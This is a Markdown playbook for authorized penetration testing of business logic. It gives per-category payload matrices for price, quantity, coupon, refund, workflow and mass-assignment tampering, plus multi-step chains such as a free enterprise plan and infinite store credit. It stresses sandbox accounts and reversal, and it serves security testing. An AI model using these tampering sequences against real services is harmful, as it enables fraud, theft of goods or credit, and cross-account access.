# Business Logic Exploitation Playbook — `godmode-business-logic`

A per-category tampering playbook. **Authorized testing only.** Business logic has no generic payload — the exploit is an unenforced assumption. For each value the server trusts, tamper it and confirm the **persisted side effect** (order status, balance, entitlement), never just an HTTP 200. Use test/sandbox accounts, test cards, and minimal amounts; reverse what you can.

`SKILL.md` carries the curated subset and the methodology (map the flow, ask skip/replay/reorder/as-other, hunt trusted values). This file is the exhaustive per-category matrix.

---

## 1. Price / total / currency

```text
unit_price:  19.99 -> 0.01 -> 0 -> -5 -> 0.001 (sub-cent)
total:       client-supplied total the server echoes into the charge (0.01)
precision:   amount=100.000001  (rounding/truncation in your favour)
currency:    USD -> IDR / VND / JPY / INR  (pay "100" of a weaker unit); also mismatched
             currency vs price-list so a stale FX rate applies
timing:      add to cart at sale price, check out after sale ends (or vice-versa)
micro-svc:   intercept the price the SPA POSTs to an internal pricing/quote service
             (frequently unvalidated between services)
coupon-vs-tax: apply discount after tax is computed so tax isn't recomputed
negative shipping / negative fee fields
```

Confirm: the order/charge is created at **your** value, not re-fetched from the catalog.

---

## 2. Quantity / amount

```text
negative:   qty=-1 / -3   -> negative line total -> credit to balance, or reduces order total
zero:       qty=0         -> free item that still unlocks free-shipping / bundle thresholds
overflow:   qty=2147483648 / 4294967296 / 1e9  -> wrap, cast-to-small-int, or float Inf
fractional: qty=1.5 / 0.1 where integers are assumed
array/dup:  items[] with the same SKU repeated to dodge a per-line cap
mismatch:   qty in the cart vs qty charged vs qty fulfilled (tamper one of three)
```

---

## 3. Coupon / voucher / gift-card / loyalty

```text
# Re-use a single-use code
apply SAVE50 -> checkout -> CANCEL order -> is SAVE50 un-consumed and reusable?
apply -> let the session expire -> re-apply
# Stack mutually-exclusive codes
coupon=WELCOME10 then STUDENT20 then FLASH30  -> do they compound?
# Apply the same code N times in ONE request
{"coupons":["SAVE50","SAVE50","SAVE50"]}       ?coupon=SAVE50&coupon=SAVE50
# Race a once-only code (highest amplification)
N parallel redemptions via single-packet attack -> applied N times (see godmode-race-condition)
# Gift-card / store-credit
apply a card to two carts concurrently -> spent twice
partial-redeem rounding so the remaining balance never decrements
# Referral / signup credit
self-refer; loop referral via throwaway accounts; claim bonus then delete+recreate
```

---

## 4. Refund / cancellation / return

```text
refund to a DIFFERENT instrument/account than the one charged
refund an item but keep it (digital goods, instant fulfilment, license key already issued)
partial-refund rounding: refund 33.34 of 100 three times -> 100.02 paid out
price-drop arbitrage: buy high -> price drops -> refund at the ORIGINAL amount
double / replayed refund; race two refund requests into the same window
cancel-after-fulfilment: receive goods, then cancel the unshipped-state order
chargeback + refund stacking (report only; never actually initiate a chargeback)
```

---

## 5. Workflow / state machine

```text
# Map R1..Rn, then per step:
SKIP:    omit the payment/validation step; call the activate/fulfil step directly
REPLAY:  send confirm/credit/disburse twice (double-credit, double-ship)
REORDER: confirm before validate; activate before pay; approve before submit
AS-OTHER: begin as user A, complete with user B's order_id/token (cross-account)
RESUME:  abandon a flow mid-way, resume from a later step with a stale/elevated state
# Self-asserted state fields the workflow may trust:
status=shipped   paid=true   approved=true   kyc_verified=true   email_verified=true
step=4           stage=complete   is_trial=false   plan=enterprise
```

Each request is individually valid; the **sequence** is the exploit. Confirm the downstream side effect (entitlement granted, money moved, no charge recorded).

---

## 6. Mass assignment / parameter tampering

```text
# Add fields the UI never sends; the server may bind them to the model:
role=admin   isAdmin=true   is_staff=true   is_superuser=true
verified=true   email_verified=true   kyc_verified=true
balance=99999   credit=99999   points=99999
plan=enterprise   account_type=premium   subscription=pro   discount_eligible=true
user_id=<victim>   owner_id=<victim>   organization_id=<other-org>
price_override=0   tax_exempt=true   free_shipping=true
# Delivery: add to JSON body, form fields, query params; try nested and snake/camel variants.
```

Pair with `godmode-idor` / `godmode-access-control` for ownership-key tampering.

---

## 7. Worked multi-step chains

```text
# Chain A — free enterprise plan
R1 POST /subscription  {plan:"enterprise"}       (sets server-side plan)
R2 (payment)  -- SKIP --
R3 POST /subscription/activate                    (checks plan, NOT paid) -> enterprise, $0

# Chain B — free item via multi-endpoint race
R1 POST /order/confirm          }
R2 POST /cart/add {sku:PRO}      }  fired in one single-packet window
-> item lands in the paid order after the total was computed

# Chain C — infinite store credit
apply gift card -> checkout with $0.01 item -> refund to store credit
-> net credit > spent, repeat (prove once, report; don't farm)

# Chain D — bypass purchase limit (scalping / API6)
create N throwaway accounts (or race the per-account check) -> exceed the per-customer cap
```

---

## 8. Proving impact (safe)

```text
- Cheapest real item at $0.01, one extra coupon redemption, a $0.01 negative balance — enough to prove, nothing material.
- Capture: full request sequence, the tampered field, and the resulting server-side STATE (not the 200).
- Races: record requests sent vs successes ("30 redemptions, 7 succeeded on a single-use code").
- Reverse everything reversible (cancel test orders, return test credit); flag irreversible actions BEFORE running and get sign-off.
```
